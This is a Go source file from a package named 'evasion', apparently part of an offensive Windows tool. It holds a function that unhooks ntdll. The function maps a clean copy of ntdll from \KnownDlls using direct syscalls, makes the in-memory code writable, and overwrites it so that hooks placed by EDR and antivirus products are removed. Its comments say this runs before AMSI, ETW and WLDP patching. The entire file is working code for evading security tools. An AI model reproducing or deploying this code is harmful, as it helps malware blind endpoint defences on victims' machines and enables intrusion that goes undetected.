//go:build windows

package evasion

import (
	"go-run/internal/winsys"
	"syscall"
	"unsafe"
)

type ntUnicodeString struct {
	Length        uint16
	MaximumLength uint16
	_             [4]byte
	Buffer        uintptr
}

type ntObjectAttributes struct {
	Length                   uint32
	_                        [4]byte
	RootDirectory            uintptr
	ObjectName               uintptr
	Attributes               uint32
	_                        [4]byte
	SecurityDescriptor       uintptr
	SecurityQualityOfService uintptr
}

// Unhook maps a clean copy of ntdll.dll from the \KnownDlls object directory
// (a pre-loaded, read-only section maintained by the Session Manager — no disk I/O,
// no Prefetch artifact), locates the .text section in both the clean mapping and
// the in-process ntdll, then byte-copies the clean .text over the hooked in-memory
// copy. This removes userland detour hooks placed by EDR/AV products.
//
// All NT calls (NtOpenSection, NtMapViewOfSection, NtProtectVirtualMemory,
// NtUnmapViewOfSection) are issued via direct syscalls — if ntdll is hooked,
// these calls never pass through the hook.
//
// Called before AMSI/ETW/WLDP patching so the patches go through unhooked code.
func Unhook() {
	nameW, err := syscall.UTF16FromString("\\KnownDlls\\ntdll.dll")
	if err != nil {
		return
	}
	var ustr ntUnicodeString
	ustr.Length = uint16(len(nameW)*2 - 2)
	ustr.MaximumLength = ustr.Length + 2
	ustr.Buffer = uintptr(unsafe.Pointer(&nameW[0]))

	var objAttrs ntObjectAttributes
	objAttrs.Length = uint32(unsafe.Sizeof(objAttrs))
	objAttrs.ObjectName = uintptr(unsafe.Pointer(&ustr))
	objAttrs.Attributes = 0x40 // OBJ_CASE_INSENSITIVE

	// Open the \KnownDlls\ntdll.dll section — SECTION_MAP_READ | SECTION_QUERY
	var secHandle uintptr
	status := winsys.DoSyscall(winsys.SSNNtOpenSection,
		uintptr(unsafe.Pointer(&secHandle)),
		0x05, // SECTION_MAP_READ | SECTION_QUERY
		uintptr(unsafe.Pointer(&objAttrs)),
		0, 0, 0, 0, 0, 0, 0, 0)
	if status != 0 || secHandle == 0 {
		return
	}
	defer winsys.DoSyscall(winsys.SSNNtClose, secHandle, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0)

	// Map the clean section read-only into our process
	var cleanBase, viewSize uintptr
	status = winsys.DoSyscall(winsys.SSNNtMapViewOfSection,
		secHandle,
		^uintptr(0), // NtCurrentProcess
		uintptr(unsafe.Pointer(&cleanBase)),
		0, 0, 0,
		uintptr(unsafe.Pointer(&viewSize)),
		2,    // ViewUnmap — unmap when handle closes
		0,
		0x02, // PAGE_READONLY
		0)
	if status != 0 || cleanBase == 0 {
		return
	}
	defer winsys.DoSyscall(winsys.SSNNtUnmapViewOfSection,
		^uintptr(0), cleanBase, 0, 0, 0, 0, 0, 0, 0, 0, 0)

	// Get the base of the in-process (possibly hooked) ntdll
	ntdllW, _ := syscall.UTF16PtrFromString("ntdll.dll")
	ntdllBase, _, _ := procGetModHandle.Call(uintptr(unsafe.Pointer(ntdllW)))
	if ntdllBase == 0 {
		return
	}

	// Walk the clean copy's section table to find .text
	ntOff  := *(*uint32)(unsafe.Pointer(cleanBase + 0x3C))
	numSec := *(*uint16)(unsafe.Pointer(cleanBase + uintptr(ntOff) + 0x06))
	optSz  := *(*uint16)(unsafe.Pointer(cleanBase + uintptr(ntOff) + 0x14))
	secTbl := cleanBase + uintptr(ntOff) + 0x18 + uintptr(optSz)

	for i := uint16(0); i < numSec; i++ {
		off  := secTbl + uintptr(i)*40
		name := *(*[8]byte)(unsafe.Pointer(off))
		if name[0] != '.' || name[1] != 't' || name[2] != 'e' || name[3] != 'x' || name[4] != 't' {
			continue
		}
		vSize  := *(*uint32)(unsafe.Pointer(off + 8))  // Misc.VirtualSize
		vAddr  := *(*uint32)(unsafe.Pointer(off + 12)) // VirtualAddress
		rawPtr := *(*uint32)(unsafe.Pointer(off + 20)) // PointerToRawData
		if vSize == 0 || rawPtr == 0 {
			break
		}
		src := cleanBase + uintptr(rawPtr)
		dst := ntdllBase + uintptr(vAddr)
		sz  := uintptr(vSize)

		// Temporarily mark the in-memory .text writable via direct syscall
		var old uint32
		base := dst
		winsys.DoSyscall(winsys.SSNNtProtectVirtualMemory,
			^uintptr(0), uintptr(unsafe.Pointer(&base)), uintptr(unsafe.Pointer(&sz)),
			0x40, uintptr(unsafe.Pointer(&old)), 0, 0, 0, 0, 0, 0) // PAGE_EXECUTE_READWRITE

		// Byte-copy clean .text over hooked in-memory copy
		for j := uintptr(0); j < sz; j++ {
			*(*byte)(unsafe.Pointer(dst + j)) = *(*byte)(unsafe.Pointer(src + j))
		}

		// Restore original protection
		winsys.DoSyscall(winsys.SSNNtProtectVirtualMemory,
			^uintptr(0), uintptr(unsafe.Pointer(&base)), uintptr(unsafe.Pointer(&sz)),
			uintptr(old), uintptr(unsafe.Pointer(&old)), 0, 0, 0, 0, 0, 0)
		break
	}
}
